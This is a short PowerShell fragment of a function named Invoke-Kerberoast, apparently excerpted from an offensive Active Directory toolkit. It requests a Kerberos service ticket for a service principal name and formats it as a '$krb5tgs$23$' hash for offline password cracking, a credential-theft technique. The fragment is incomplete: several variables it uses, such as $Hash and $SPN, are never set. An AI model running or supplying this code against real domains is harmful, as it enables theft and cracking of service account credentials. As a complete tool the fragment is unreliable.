function Invoke-Kerberoast {
  $Ticket = New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList $UserSPN
  $HashFormat = "`$krb5tgs`$23`$*$SamAccountName`$$UserDomain`$$SPN*`$$Hash"
}
